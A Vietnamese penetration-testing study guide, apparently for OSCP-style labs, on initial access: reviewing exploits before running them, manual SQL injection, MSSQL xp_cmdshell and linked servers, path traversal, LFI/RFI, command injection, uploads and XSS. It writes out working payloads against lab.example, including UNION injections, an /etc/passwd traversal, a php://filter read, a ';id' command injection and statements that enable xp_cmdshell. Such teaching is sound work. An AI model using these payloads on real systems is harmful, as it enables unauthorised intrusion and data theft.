# 03 · Initial access — chọn hướng từ bằng chứng

[Mục lục](../README.md) · [Quy ước](../README.md#quy-ước)

## Tra cứu nhanh

- [CVE · quy trình đọc exploit trước khi chạy](#cve--quy-trình-đọc-exploit-trước-khi-chạy)
- [Database · kiểm tra quyền của phiên hiện tại](#database--kiểm-tra-quyền-của-phiên-hiện-tại)
- [Manual SQLi: kiểm chứng trước khi lấy dữ liệu](#manual-sqli-kiểm-chứng-trước-khi-lấy-dữ-liệu)
- [MSSQL: linked server và OS context](#mssql-linked-server-và-os-context)
- [Traversal, LFI, wrapper và RFI](#traversal-lfi-wrapper-và-rfi)
- [Command injection, upload và XSS: proof nhỏ](#command-injection-upload-và-xss-proof-nhỏ)

| Hướng | Dấu hiệu | Điều kiện cần xác nhận | Bước kiểm chứng nhỏ |
| --- | --- | --- | --- |
| CVE ứng dụng | Product/version hoặc chức năng khớp advisory | Version, config, auth, platform, endpoint | Đọc exploit; xác nhận hành vi tối thiểu trước |
| SQL injection | Tham số làm đổi lỗi/kết quả/thời gian | Input đi vào truy vấn; xác định DBMS và ngữ cảnh | So sánh baseline với cặp true/false hoặc phép thử phù hợp |
| Path traversal | Tham số chọn file, download, template | Có thể thoát thư mục dự kiến và đọc file | Đọc một file lab có nội dung nhận biết được |
| LFI → thực thi | File được include bởi runtime | Đọc được file + nội dung được kiểm soát + được diễn giải thành code | Chứng minh từng điều kiện; đọc được log chưa đủ |
| RFI | Include nhận URL bên ngoài | Runtime/config cho phép, đích có đường kết nối ra | Kiểm chứng tải file và hành vi include trong lab |
| Upload | Chức năng nhận file | Nơi lưu, đổi tên, quyền truy cập và handler thực thi | Upload file đánh dấu vô hại, tìm URL, kiểm tra cách xử lý |
| Command injection | Input ảnh hưởng lệnh hệ điều hành | OS, shell, quote, separator và kiểu output | Lệnh nhận diện nhỏ như `id` hoặc `whoami` |
| XSS | Input đi vào ngữ cảnh browser có thể thực thi | Context, encoding, sink, tương tác và quyền người xem | PoC vô hại; chứng minh execution thay vì chỉ reflection |
| Credential | Config/backup/vault/hash/tài khoản được cấp | Đúng identity, local hay domain, đúng dịch vụ | Thử cặp có căn cứ; phân biệt auth thành công với quyền thực thi |

**SQLi theo cách đọc phản hồi:** error-based tận dụng thông báo DB; UNION-based cần số cột/kiểu tương thích và cột hiển thị; boolean-based cần cặp điều kiện đối chứng; time-based cần lặp lại so với độ trễ nền. Một lần HTTP 500 hoặc một lần phản hồi chậm chưa xác nhận SQLi.

## CVE · quy trình đọc exploit trước khi chạy

```bash
searchsploit '<PRODUCT> <VERSION>'
EDB_ID='REPLACE_WITH_MATCHING_ID'
searchsploit -x "$EDB_ID"
searchsploit -m "$EDB_ID"
```

Kiểm tra: exploit yêu cầu đăng nhập không; có hard-code IP/path không; chạy code gì trên máy học viên; tạo/xóa file gì trên đích; payload dành cho OS/architecture nào. Lưu URL và thay đổi cần thiết để tái hiện. Đừng coi tên CVE hoặc một banner là kết luận.

## Database · kiểm tra quyền của phiên hiện tại

MSSQL — chạy trong SQL client đã đăng nhập:

```sql
SELECT @@VERSION;
SELECT SYSTEM_USER, USER_NAME(), ORIGINAL_LOGIN();
SELECT IS_SRVROLEMEMBER('sysadmin');
SELECT name FROM sys.databases WHERE HAS_DBACCESS(name) = 1;
SELECT * FROM fn_my_permissions(NULL, 'SERVER');

SELECT TABLE_SCHEMA, TABLE_NAME
FROM INFORMATION_SCHEMA.TABLES
WHERE TABLE_TYPE = 'BASE TABLE';

SELECT name, data_source, is_rpc_out_enabled
FROM sys.servers WHERE is_linked = 1;
```

MySQL — đọc metadata trước khi chọn dữ liệu cần thiết:

```sql
SELECT VERSION(), USER(), CURRENT_USER();
SHOW DATABASES;
SHOW GRANTS;
```

**MSSQL → OS:** `xp_cmdshell` cần quyền/cấu hình phù hợp; context có thể là service account hoặc proxy account. Nó không mặc định cho SYSTEM. Linked server là một ranh giới quyền khác; kiểm tra login mapping và RPC Out thay vì suy từ quyền trên server đầu. [Microsoft · xp\_cmdshell](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql)

**Credential và hash:** nhận diện định dạng trước khi chọn công cụ; crack offline khác password guessing online. Password reuse chỉ thử có chọn lọc trong lab; xem lockout policy trước. Trong tài liệu chỉ ghi **nguồn phát hiện, loại credential và phạm vi quyền**, không ghi mật khẩu, hash hay private key.

## Manual SQLi: kiểm chứng trước khi lấy dữ liệu

Ví dụ cho **tham số số** trong một lab được dựng để thử; không áp y nguyên vào string/JSON context:

```bash
BASE_URL='http://lab.example'
curl -sS -G "$BASE_URL/item.php" --data-urlencode 'id=1'
curl -sS -G "$BASE_URL/item.php" --data-urlencode 'id=1 AND 1=1'
curl -sS -G "$BASE_URL/item.php" --data-urlencode 'id=1 AND 1=2'
```

Giữ cookie/header/session và các input khác không đổi. So nội dung, row count, status và thời gian nhiều lần. Boolean khác nhau chỉ có ý nghĩa khi đã loại trừ logic ứng dụng/cache.

Trong SQL context đã xác nhận:

```sql
-- UNION cần đúng số cột và kiểu dữ liệu; NULL hỗ trợ dò kiểu
1 ORDER BY 3
1 UNION SELECT NULL,NULL,NULL

-- Ví dụ MySQL: cột thứ hai đã được xác nhận hiển thị
1 UNION SELECT NULL,VERSION(),NULL
```

Comment, quote và hàm phụ thuộc DBMS. Time-based cần baseline và lặp lại, không suy từ một lần chậm. Đọc metadata → schema/table/column liên quan → dữ liệu tối thiểu cần cho mục tiêu. [PortSwigger · SQL injection](https://portswigger.net/web-security/sql-injection)

## MSSQL: linked server và OS context

Kết nối SQL/Windows auth nằm ở [Recon](01-recon.md#9-database-remote-access-và-nfs). Sau khi đăng nhập:

```sql
-- Metadata, không tự thay đổi cấu hình
SELECT name, value_in_use FROM sys.configurations
WHERE name IN ('show advanced options', 'xp_cmdshell');

EXEC sp_linkedservers;
EXEC sp_helplinkedsrvlogin;
EXEC ('SELECT SYSTEM_USER, USER_NAME(), IS_SRVROLEMEMBER(''sysadmin'')')
AT [LAB_LINKED_SERVER];

-- Chỉ khi feature và quyền đã phù hợp trong lab
EXEC master..xp_cmdshell 'whoami';
```

Không mặc định quyền ở server đầu truyền nguyên sang linked server. Login mapping, RPC Out, SQL role và quyền remote cần xác nhận riêng. `xp_cmdshell` có thể chạy bằng SQL service account hoặc proxy account, không mặc định SYSTEM.

Nếu **bài lab yêu cầu** bật feature và có đủ quyền, ghi trạng thái ban đầu trước:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

Đây là thay đổi cấu hình; sau proof phải khôi phục đúng giá trị ban đầu. Không chạy lệnh bật feature như bước enumeration mặc định. [Microsoft · xp_cmdshell](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql)

MySQL, sau khi chọn một DB thực sự truy cập được:

```sql
SHOW TABLES;
SHOW COLUMNS FROM lab_table;
SELECT * FROM lab_table LIMIT 5;
```

Đọc được dữ liệu không tự cho quyền ghi filesystem hoặc thực thi OS command; còn cần grants, server config, đường dẫn và context.

## Traversal, LFI, wrapper và RFI

```bash
BASE_URL='http://lab.example'

# File lab có nội dung đã biết; --data-urlencode tránh quote/encoding sai
curl -sS -G "$BASE_URL/index.php" \
  --data-urlencode 'page=../../../../etc/passwd'

# PHP filter để đọc source nếu include context/wrapper được phép
curl -sS -G "$BASE_URL/index.php" \
  --data-urlencode 'page=php://filter/convert.base64-encode/resource=index.php'
```

Decode đúng phần Base64 lấy được từ response, không decode toàn bộ HTML. `php://filter` có thể hỗ trợ source disclosure; không mặc định tạo RCE. [PHP wrapper manual](https://www.php.net/manual/en/wrappers.php.php)

LFI → log/session poisoning cần đồng thời: file có thể đọc/include, kiểm soát được phần nội dung, runtime diễn giải phần đó và path/permission đúng. Session path không luôn là `/tmp/sess_ID`; cấu hình/runtime quyết định. RFI còn phụ thuộc wrapper/config như `allow_url_include` và connectivity.

Đọc `/etc/passwd` cho shell đăng nhập cấu hình của user, **không xác định shell đang thực thi command của web app**. Kiểm tra trực tiếp execution context.

## Command injection, upload và XSS: proof nhỏ

```bash
BASE_URL='http://lab.example'
# Chỉ trên chức năng lab đã xác định input được đưa vào command
curl -i "$BASE_URL/check" --data-urlencode 'host=127.0.0.1;id'

# Upload marker để tìm nơi lưu và cách backend xử lý
printf 'OSCP-LAB-MARKER\n' > lab-marker.txt
curl -i -F 'file=@lab-marker.txt;type=text/plain' "$BASE_URL/upload"
```

- Command injection: separator và quoting phụ thuộc Bash/sh/CMD/PowerShell. Hãy chứng minh `id/whoami` trước khi thử shell.
- Upload: kiểm tra extension, MIME, rename, download path, executable handler, archive extraction và xử lý phía sau. “Upload được PHP” không đồng nghĩa file được web server thực thi.
- XSS: reflection của `< > ' "` chưa đủ; cần code chạy ở đúng context/sink. Stored XSS có thể lợi dụng phiên quyền cao, nhưng ví dụ WordPress add-admin trong nguồn phụ thuộc nonce/endpoint/role cụ thể; không chép payload dài thành công thức chung.
- Nếu command có chạy nhưng không thấy output, cân nhắc kênh callback **marker** do lab kiểm soát; đừng gửi dữ liệu bí mật tới webhook bên thứ ba.

Nguồn nền: [Module 3 · Web attacks](https://app.notion.com/p/a8e1f25bebdd4c69ba8d1c050213af9a), [Module 4 · SQLi](https://app.notion.com/p/bb6f10f7250e4c528a89e2e6606178ca), cùng các ví dụ trong PEN-200 và Resource. Phân biệt file read với thực thi được đối chiếu thêm với [PortSwigger · Path traversal](https://portswigger.net/web-security/file-path-traversal).

---

[← 02 · Web enumeration](02-web-enumeration.md) · [04 · Shell & file →](04-shell-file-transfer.md)
